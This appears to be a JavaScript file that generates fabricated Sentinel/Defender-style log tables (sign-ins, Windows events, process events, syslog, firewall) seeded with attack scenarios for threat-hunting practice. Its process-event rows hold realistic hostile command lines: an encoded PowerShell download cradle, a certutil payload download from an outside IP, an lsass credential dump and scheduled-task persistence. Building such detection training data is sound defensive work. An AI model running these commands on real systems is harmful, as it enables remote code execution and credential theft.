/* KQL Local — synthetic sample datasets (deterministic). Schemas mirror Microsoft Sentinel /
 * Defender tables so that common hunting queries run unchanged. All data is fabricated. */
(function (K) {
  'use strict';
  function rng(seed) { return function () { seed |= 0; seed = seed + 0x6D2B79F5 | 0; let t = Math.imul(seed ^ seed >>> 15, 1 | seed); t = t + Math.imul(t ^ t >>> 7, 61 | t) ^ t; return ((t ^ t >>> 14) >>> 0) / 4294967296; }; }
  const MIN = 60000, HOUR = 3600000, DAY = 86400000;

  K.makeSamples = function (nowMs) {
    const now = Math.floor((nowMs || Date.now()) / MIN) * MIN;
    const R = rng(1337);
    const pick = (a) => a[Math.floor(R() * a.length)];
    const int = (a, b) => a + Math.floor(R() * (b - a + 1));
    const ts = (daysBack) => now - Math.floor(R() * daysBack * DAY);
    const users = ['a.khan', 'j.hernandez', 'm.chen', 's.ivanova', 'p.okafor', 'l.rossi', 'd.miller', 'e.novak', 'r.singh', 'k.tanaka', 'f.dubois', 'o.haddad', 'n.berg', 'c.walsh', 't.nguyen', 'b.costa', 'h.yilmaz', 'g.fischer', 'i.mensah', 'v.petrov', 'w.zhou', 'y.cohen', 'z.alvarez', 'q.murphy', 'u.larsen'];
    const domain = 'contoso.com';
    const upn = (u) => u + '@' + domain;
    const tables = [];

    // ---------------------------------------------------------------- SigninLogs
    {
      const apps = ['Microsoft Teams', 'Office 365 Exchange Online', 'Microsoft Azure Portal', 'SharePoint Online', 'Azure DevOps', 'Microsoft Graph Explorer', 'Salesforce'];
      const locs = [['US', 'Seattle', 47.6, -122.3], ['US', 'New York', 40.7, -74.0], ['GB', 'London', 51.5, -0.1], ['DE', 'Berlin', 52.5, 13.4], ['IN', 'Bengaluru', 12.97, 77.6], ['JP', 'Tokyo', 35.7, 139.7]];
      const home = {}; users.forEach((u, i) => { home[u] = locs[i % locs.length]; });
      const ipOf = {}; users.forEach((u, i) => { ipOf[u] = '20.' + (40 + i) + '.' + int(1, 250) + '.' + int(1, 250); });
      const oses = [['Windows 10', 'Edge 120.0'], ['Windows 11', 'Chrome 121.0'], ['MacOs', 'Safari 17.2'], ['iOS 17', 'Mobile Safari'], ['Android 14', 'Chrome Mobile']];
      const cols = [['TimeGenerated', 'datetime'], ['UserPrincipalName', 'string'], ['UserDisplayName', 'string'], ['IPAddress', 'string'], ['Location', 'string'], ['AppDisplayName', 'string'], ['ClientAppUsed', 'string'], ['ResultType', 'string'], ['ResultDescription', 'string'], ['ConditionalAccessStatus', 'string'], ['RiskLevelDuringSignIn', 'string'], ['AuthenticationRequirement', 'string'], ['DeviceDetail', 'dynamic'], ['LocationDetails', 'dynamic'], ['UserAgent', 'string'], ['CorrelationId', 'string']];
      const rows = [];
      const guid = () => 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, (c) => { const r = Math.floor(R() * 16); return (c === 'x' ? r : (r & 3 | 8)).toString(16); });
      const disp = (u) => u.split('.').map(p => p[0].toUpperCase() + p.slice(1)).join(' ').replace(/^(\w) /, '$1. ');
      const row = (t, u, ip, loc, app, rt, desc, risk, os, ca) => {
        const o = os || pick(oses);
        rows.push([t, upn(u), disp(u), ip, loc[0], app, pick(['Browser', 'Mobile Apps and Desktop clients', 'Browser', 'Browser']), rt, desc, ca || (rt === '0' ? pick(['success', 'notApplied']) : 'notApplied'), risk || 'none', pick(['singleFactorAuthentication', 'multiFactorAuthentication']),
          { operatingSystem: o[0], browser: o[1], isCompliant: R() > 0.2, isManaged: R() > 0.3, trustType: pick(['Azure AD joined', 'Hybrid Azure AD joined', '']) },
          { city: loc[1], countryOrRegion: loc[0], geoCoordinates: { latitude: loc[2], longitude: loc[3] } },
          'Mozilla/5.0 (' + o[0] + ') ' + o[1], guid()]);
      };
      for (let i = 0; i < 2600; i++) {
        const u = pick(users);
        const ok = R() > 0.07;
        row(ts(7), u, ipOf[u], home[u], pick(apps), ok ? '0' : pick(['50126', '50074', '50140']), ok ? '' : pick(['Invalid username or password or Invalid on-premise username or password.', 'Strong Authentication is required.', 'This error occurred due to "Keep me signed in" interrupt when the user was signing in.']));
      }
      // password spray: one IP, many users, minutes apart
      const sprayIp = '185.220.101.47', sprayStart = now - 2 * DAY - 3 * HOUR;
      users.forEach((u, i) => row(sprayStart + i * 47000, u, sprayIp, ['NL', 'Amsterdam', 52.37, 4.9], 'Office 365 Exchange Online', u === 'j.hernandez' ? '0' : '50126', u === 'j.hernandez' ? '' : 'Invalid username or password or Invalid on-premise username or password.', 'medium', ['Linux', 'python-requests 2.31']));
      // impossible travel
      const tt = now - 1 * DAY - 5 * HOUR;
      row(tt, 'm.chen', ipOf['m.chen'], home['m.chen'], 'Microsoft Teams', '0', '', 'none');
      row(tt + 22 * MIN, 'm.chen', '91.243.85.12', ['RU', 'Moscow', 55.75, 37.6], 'Microsoft Azure Portal', '0', '', 'high', ['Windows 10', 'Chrome 96.0']);
      // locked account
      for (let k = 0; k < 6; k++) row(now - 4 * HOUR + k * 30000, 's.ivanova', '103.75.190.11', ['VN', 'Hanoi', 21.0, 105.8], 'Microsoft Azure Portal', k < 5 ? '50126' : '50053', k < 5 ? 'Invalid username or password or Invalid on-premise username or password.' : 'Account is locked because user tried to sign in too many times with an incorrect user ID or password.', 'medium');
      rows.sort((a, b) => a[0] - b[0]);
      tables.push({ name: 'SigninLogs', columns: cols.map(c => ({ name: c[0], type: c[1] })), rows });
    }

    // ---------------------------------------------------------------- SecurityEvent
    {
      const hosts = ['DC01.contoso.com', 'DC02.contoso.com', 'SRV-FS01.contoso.com', 'SRV-SQL01.contoso.com', 'WS-0042.contoso.com', 'WS-0107.contoso.com', 'WS-0233.contoso.com', 'WS-0350.contoso.com'];
      const cols = [['TimeGenerated', 'datetime'], ['Computer', 'string'], ['EventID', 'int'], ['Activity', 'string'], ['Account', 'string'], ['AccountType', 'string'], ['TargetUserName', 'string'], ['SubjectUserName', 'string'], ['LogonType', 'int'], ['IpAddress', 'string'], ['WorkstationName', 'string'], ['Process', 'string'], ['NewProcessName', 'string'], ['CommandLine', 'string'], ['ParentProcessName', 'string'], ['ServiceName', 'string'], ['MemberName', 'string']];
      const ACT = { 4624: '4624 - An account was successfully logged on.', 4625: '4625 - An account failed to log on.', 4634: '4634 - An account was logged off.', 4688: '4688 - A new process has been created.', 4672: '4672 - Special privileges assigned to new logon.', 4720: '4720 - A user account was created.', 4732: '4732 - A member was added to a security-enabled local group.', 4697: '4697 - A service was installed in the system.', 1102: '1102 - The audit log was cleared.' };
      const rows = [];
      const ev = (t, host, id, user, o) => {
        o = o || {};
        rows.push([t, host, id, ACT[id], 'CONTOSO\\' + user, user.endsWith('$') ? 'Machine' : 'User', o.target || user, o.subject || user, o.lt === undefined ? (id === 4624 || id === 4625 ? pick([2, 3, 3, 3, 10]) : null) : o.lt, o.ip || (id === 4624 || id === 4625 ? '10.0.' + int(1, 20) + '.' + int(2, 250) : '-'), o.ws || '', o.proc || '', o.newproc || '', o.cmd || '', o.parent || '', o.svc || '', o.member || '']);
      };
      const procs = [['C:\\Windows\\System32\\svchost.exe', 'svchost.exe -k netsvcs -p', 'C:\\Windows\\System32\\services.exe'], ['C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE', '"OUTLOOK.EXE"', 'C:\\Windows\\explorer.exe'], ['C:\\Windows\\System32\\cmd.exe', 'cmd.exe /c ipconfig /all', 'C:\\Windows\\explorer.exe'], ['C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', '"chrome.exe" --type=renderer', 'C:\\Windows\\explorer.exe'], ['C:\\Windows\\System32\\taskhostw.exe', 'taskhostw.exe', 'C:\\Windows\\System32\\svchost.exe']];
      for (let i = 0; i < 3800; i++) {
        const h = pick(hosts), u = pick(users.slice(0, 18)).replace('.', '');
        const r = R();
        if (r < 0.45) ev(ts(7), h, 4624, u);
        else if (r < 0.6) ev(ts(7), h, 4634, u, { lt: null, ip: '-' });
        else if (r < 0.68) ev(ts(7), h, 4625, u);
        else if (r < 0.78) ev(ts(7), h, 4672, u, { lt: null, ip: '-' });
        else { const p = pick(procs); ev(ts(7), h, 4688, u, { lt: null, ip: '-', proc: p[0].split('\\').pop(), newproc: p[0], cmd: p[1], parent: p[2] }); }
      }
      // brute force then success on SRV-FS01
      const bf = now - 3 * DAY - 2 * HOUR;
      for (let k = 0; k < 48; k++) ev(bf + k * 4000, 'SRV-FS01.contoso.com', 4625, 'administrator', { lt: 3, ip: '10.10.5.23', ws: 'KALI' });
      ev(bf + 48 * 4000 + 2000, 'SRV-FS01.contoso.com', 4624, 'administrator', { lt: 3, ip: '10.10.5.23', ws: 'KALI' });
      // persistence on SRV-FS01
      ev(bf + 20 * MIN, 'SRV-FS01.contoso.com', 4720, 'administrator', { lt: null, ip: '-', target: 'svc_backup2' });
      ev(bf + 21 * MIN, 'SRV-FS01.contoso.com', 4732, 'administrator', { lt: null, ip: '-', target: 'Administrators', member: 'CONTOSO\\svc_backup2' });
      ev(bf + 25 * MIN, 'SRV-FS01.contoso.com', 4697, 'administrator', { lt: null, ip: '-', svc: 'WinUpdateHelper' });
      ev(bf + 40 * MIN, 'SRV-FS01.contoso.com', 1102, 'administrator', { lt: null, ip: '-' });
      // encoded powershell on WS-0042
      const enc = 'SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8ANAA1AC4AMQA1ADMALgAxADYAMAAuADIALwBhACcAKQA=';
      ev(now - 20 * HOUR, 'WS-0042.contoso.com', 4688, 'pokafor', { lt: null, ip: '-', proc: 'powershell.exe', newproc: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', cmd: 'powershell.exe -nop -w hidden -enc ' + enc, parent: 'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE' });
      rows.sort((a, b) => a[0] - b[0]);
      tables.push({ name: 'SecurityEvent', columns: cols.map(c => ({ name: c[0], type: c[1] })), rows: rows.map(r => r.map((v, i) => cols[i][1] === 'string' && v === null ? '' : v)) });
    }

    // ---------------------------------------------------------------- DeviceProcessEvents
    {
      const devs = ['ws-0042.contoso.com', 'ws-0107.contoso.com', 'ws-0233.contoso.com', 'ws-0350.contoso.com', 'srv-fs01.contoso.com'];
      const cols = [['Timestamp', 'datetime'], ['DeviceName', 'string'], ['AccountName', 'string'], ['FileName', 'string'], ['FolderPath', 'string'], ['ProcessCommandLine', 'string'], ['ProcessId', 'long'], ['InitiatingProcessFileName', 'string'], ['InitiatingProcessCommandLine', 'string'], ['SHA256', 'string'], ['ActionType', 'string']];
      const hex = (n) => { let s = ''; for (let i = 0; i < n; i++) s += Math.floor(R() * 16).toString(16); return s; };
      const benign = [['chrome.exe', 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', '"chrome.exe" --type=gpu-process', 'explorer.exe'], ['teams.exe', 'C:\\Users\\%u\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe', '"Teams.exe" --system-initiated', 'explorer.exe'], ['svchost.exe', 'C:\\Windows\\System32\\svchost.exe', 'svchost.exe -k LocalService', 'services.exe'], ['git.exe', 'C:\\Program Files\\Git\\cmd\\git.exe', 'git fetch origin', 'code.exe'], ['msedge.exe', 'C:\\Program Files (x86)\\Microsoft\\Edge\\Application\\msedge.exe', '"msedge.exe" --profile-directory=Default', 'explorer.exe'], ['notepad.exe', 'C:\\Windows\\System32\\notepad.exe', 'notepad.exe C:\\Users\\%u\\Desktop\\notes.txt', 'explorer.exe'], ['powershell.exe', 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'powershell.exe -File C:\\Scripts\\inventory.ps1', 'svchost.exe']];
      const hashes = {}; benign.forEach(b => { hashes[b[0]] = hex(64); });
      const rows = [];
      for (let i = 0; i < 2400; i++) {
        const b = pick(benign), u = pick(users.slice(0, 12)).replace('.', '');
        rows.push([ts(7), pick(devs), u, b[0], b[1].replace('%u', u), b[2].replace('%u', u), int(1000, 30000), b[3], b[3], hashes[b[0]], 'ProcessCreated']);
      }
      const t0 = now - 20 * HOUR;
      const mal = [
        [0, 'ws-0042.contoso.com', 'pokafor', 'powershell.exe', 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8ANAA1AC4AMQA1ADMALgAxADYAMAAuADIALwBhACcAKQA=', 'WINWORD.EXE', '"WINWORD.EXE" /n "C:\\Users\\pokafor\\Downloads\\Invoice_8841.docm"'],
        [3, 'ws-0042.contoso.com', 'pokafor', 'certutil.exe', 'C:\\Windows\\System32\\certutil.exe', 'certutil.exe -urlcache -split -f http://45.153.160.2/u.bin C:\\Users\\Public\\u.bin', 'powershell.exe', 'powershell.exe -nop -w hidden'],
        [6, 'ws-0042.contoso.com', 'pokafor', 'rundll32.exe', 'C:\\Windows\\System32\\rundll32.exe', 'rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Users\\Public\\lsass.dmp full', 'cmd.exe', 'cmd.exe /c'],
        [9, 'ws-0042.contoso.com', 'pokafor', 'schtasks.exe', 'C:\\Windows\\System32\\schtasks.exe', 'schtasks /create /tn "OneDrive Sync" /tr C:\\Users\\Public\\u.exe /sc minute /mo 15', 'cmd.exe', 'cmd.exe /c'],
        [12, 'ws-0107.contoso.com', 'dmiller', 'whoami.exe', 'C:\\Windows\\System32\\whoami.exe', 'whoami /all', 'cmd.exe', 'cmd.exe'],
        [13, 'ws-0107.contoso.com', 'dmiller', 'net.exe', 'C:\\Windows\\System32\\net.exe', 'net group "Domain Admins" /domain', 'cmd.exe', 'cmd.exe']
      ];
      for (const m of mal) rows.push([t0 + m[0] * MIN, m[1], m[2], m[3], m[4], m[5], int(1000, 30000), m[6], m[7], hex(64), 'ProcessCreated']);
      rows.sort((a, b) => a[0] - b[0]);
      tables.push({ name: 'DeviceProcessEvents', columns: cols.map(c => ({ name: c[0], type: c[1] })), rows });
    }

    // ---------------------------------------------------------------- Syslog
    {
      const hosts = ['web-01', 'web-02', 'bastion', 'db-01'];
      const cols = [['TimeGenerated', 'datetime'], ['Computer', 'string'], ['HostIP', 'string'], ['Facility', 'string'], ['SeverityLevel', 'string'], ['ProcessName', 'string'], ['ProcessID', 'int'], ['SyslogMessage', 'string']];
      const ip = { 'web-01': '10.20.0.11', 'web-02': '10.20.0.12', 'bastion': '10.20.0.5', 'db-01': '10.20.1.20' };
      const rows = [];
      const msgs = [['cron', 'info', 'CRON', () => '(root) CMD (/usr/lib/sa/sa1 1 1)'], ['daemon', 'info', 'systemd', () => 'Started Session ' + int(100, 9999) + ' of user ' + pick(['deploy', 'ubuntu', 'backup']) + '.'], ['authpriv', 'info', 'sshd', () => 'Accepted publickey for deploy from 10.20.0.' + int(2, 9) + ' port ' + int(40000, 65000) + ' ssh2: ED25519 SHA256:' + 'Zx8' + int(1000, 9999)], ['kern', 'warning', 'kernel', () => '[UFW BLOCK] IN=eth0 OUT= SRC=198.51.100.' + int(1, 254) + ' DST=10.20.0.11 PROTO=TCP SPT=' + int(1024, 65000) + ' DPT=' + pick([23, 445, 3389, 8080])], ['authpriv', 'notice', 'sudo', () => pick(['deploy', 'ubuntu']) + ' : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx']];
      for (let i = 0; i < 1400; i++) { const h = pick(hosts), m = pick(msgs); rows.push([ts(7), h, ip[h], m[0], m[1], m[2], int(300, 40000), m[3]()]); }
      const st = now - 30 * HOUR;
      const names = ['root', 'admin', 'oracle', 'test', 'ubuntu', 'postgres', 'git', 'user'];
      for (let k = 0; k < 120; k++) rows.push([st + k * 9000, 'bastion', ip.bastion, 'authpriv', 'info', 'sshd', 31337, 'Failed password for ' + (k % 3 ? 'invalid user ' : '') + names[k % names.length] + ' from 203.0.113.77 port ' + int(30000, 60000) + ' ssh2']);
      rows.push([st + 121 * 9000, 'bastion', ip.bastion, 'authpriv', 'info', 'sshd', 31337, 'Accepted password for git from 203.0.113.77 port 51515 ssh2']);
      rows.sort((a, b) => a[0] - b[0]);
      tables.push({ name: 'Syslog', columns: cols.map(c => ({ name: c[0], type: c[1] })), rows });
    }

    // ---------------------------------------------------------------- CommonSecurityLog (firewall)
    {
      const cols = [['TimeGenerated', 'datetime'], ['DeviceVendor', 'string'], ['DeviceProduct', 'string'], ['Activity', 'string'], ['DeviceAction', 'string'], ['SourceIP', 'string'], ['SourcePort', 'int'], ['DestinationIP', 'string'], ['DestinationPort', 'int'], ['Protocol', 'string'], ['ApplicationProtocol', 'string'], ['SentBytes', 'long'], ['ReceivedBytes', 'long'], ['RequestURL', 'string']];
      const rows = [];
      const dsts = [['52.96.88.1', 443, 'ssl', 'outlook.office365.com'], ['140.82.114.4', 443, 'ssl', 'github.com'], ['142.250.72.14', 443, 'ssl', 'www.google.com'], ['13.107.42.14', 443, 'ssl', 'teams.microsoft.com'], ['10.20.1.20', 5432, 'postgres', ''], ['8.8.8.8', 53, 'dns', '']];
      const fw = (t, src, dst, dport, app, act, sent, recv, url) => rows.push([t, 'Palo Alto Networks', 'PAN-OS', act === 'deny' ? 'TRAFFIC deny' : 'TRAFFIC end', act, src, int(1024, 65535), dst, dport, dport === 53 ? 'UDP' : 'TCP', app, sent, recv, url]);
      for (let i = 0; i < 2200; i++) { const d = pick(dsts); fw(ts(7), '10.1.' + int(1, 9) + '.' + int(10, 200), d[0], d[1], d[2], R() > 0.04 ? 'allow' : 'deny', int(300, 90000), int(500, 900000), d[3]); }
      // beaconing every ~60s with jitter
      const bs = now - 18 * HOUR;
      for (let k = 0; k < 480; k++) fw(bs + k * 60000 + int(-4000, 4000), '10.1.4.88', '45.153.160.2', 443, 'ssl', 'allow', int(400, 520), int(900, 1300), '45.153.160.2');
      // exfiltration burst: large uploads from the beaconing host in one half hour
      const ex = now - 9 * HOUR;
      for (let k = 0; k < 40; k++) fw(ex + k * 40000, '10.1.4.88', '45.153.160.9', 443, 'ssl', 'allow', int(2500000, 4000000), int(900, 1300), 'files.45-153-160-9.example');
      // port scan
      const ps = now - 6 * HOUR;
      for (let p = 1; p <= 300; p++) fw(ps + p * 300, '10.10.5.23', '10.1.2.40', p * 3 % 1024 + 1, 'not-applicable', 'deny', 74, 0, '');
      rows.sort((a, b) => a[0] - b[0]);
      tables.push({ name: 'CommonSecurityLog', columns: cols.map(c => ({ name: c[0], type: c[1] })), rows });
    }

    // ---------------------------------------------------------------- StormEvents (synthetic, same schema as the ADX sample)
    {
      const states = ['TEXAS', 'KANSAS', 'IOWA', 'ILLINOIS', 'MISSOURI', 'GEORGIA', 'FLORIDA', 'OKLAHOMA', 'NEBRASKA', 'MINNESOTA', 'NORTH CAROLINA', 'PENNSYLVANIA', 'NEW YORK', 'CALIFORNIA', 'COLORADO', 'ALABAMA'];
      const types = ['Thunderstorm Wind', 'Hail', 'Flash Flood', 'Drought', 'Winter Weather', 'Winter Storm', 'Heavy Snow', 'High Wind', 'Tornado', 'Flood', 'Heat', 'Lightning', 'Dense Fog'];
      const sources = ['Trained Spotter', 'Public', 'Law Enforcement', 'Emergency Manager', 'Broadcast Media', 'NWS Storm Survey', 'COOP Observer'];
      const cols = [['StartTime', 'datetime'], ['EndTime', 'datetime'], ['EpisodeId', 'int'], ['EventId', 'int'], ['State', 'string'], ['EventType', 'string'], ['InjuriesDirect', 'int'], ['InjuriesIndirect', 'int'], ['DeathsDirect', 'int'], ['DeathsIndirect', 'int'], ['DamageProperty', 'int'], ['DamageCrops', 'int'], ['Source', 'string'], ['BeginLocation', 'string'], ['EndLocation', 'string'], ['BeginLat', 'real'], ['BeginLon', 'real'], ['EndLat', 'real'], ['EndLon', 'real'], ['EpisodeNarrative', 'string'], ['EventNarrative', 'string'], ['StormSummary', 'dynamic']];
      const rows = [];
      const y0 = Date.UTC(2007, 0, 1);
      for (let i = 0; i < 1500; i++) {
        const st = y0 + Math.floor(R() * 364 * DAY), et = st + int(0, 600) * MIN;
        const ty = pick(types), s = pick(states);
        const lat = 25 + R() * 22, lon = -120 + R() * 45;
        const inj = R() < 0.05 ? int(1, 20) : 0, death = R() < 0.01 ? int(1, 3) : 0;
        const dmg = R() < 0.3 ? int(1, 500) * 1000 : 0;
        rows.push([st, et, 1000 + Math.floor(i / 3), 7000 + i, s, ty, inj, R() < 0.01 ? 1 : 0, death, 0, dmg, R() < 0.05 ? int(1, 100) * 1000 : 0, pick(sources), 'LOC ' + int(1, 99), 'LOC ' + int(1, 99), +lat.toFixed(4), +lon.toFixed(4), +(lat + R() * 0.2).toFixed(4), +(lon + R() * 0.2).toFixed(4), 'Synthetic episode narrative ' + i, 'Synthetic ' + ty.toLowerCase() + ' report in ' + s.toLowerCase() + '.', { TotalDamages: dmg, StartTime: K.fmtDatetime(st), EndTime: K.fmtDatetime(et), Details: { Description: 'Synthetic ' + ty, Location: s } }]);
      }
      rows.sort((a, b) => a[0] - b[0]);
      tables.push({ name: 'StormEvents', columns: cols.map(c => ({ name: c[0], type: c[1] })), rows });
    }
    tables.forEach(t => { t.format = 'sample'; });
    return tables;
  };
})(globalThis.KQL = globalThis.KQL || {});
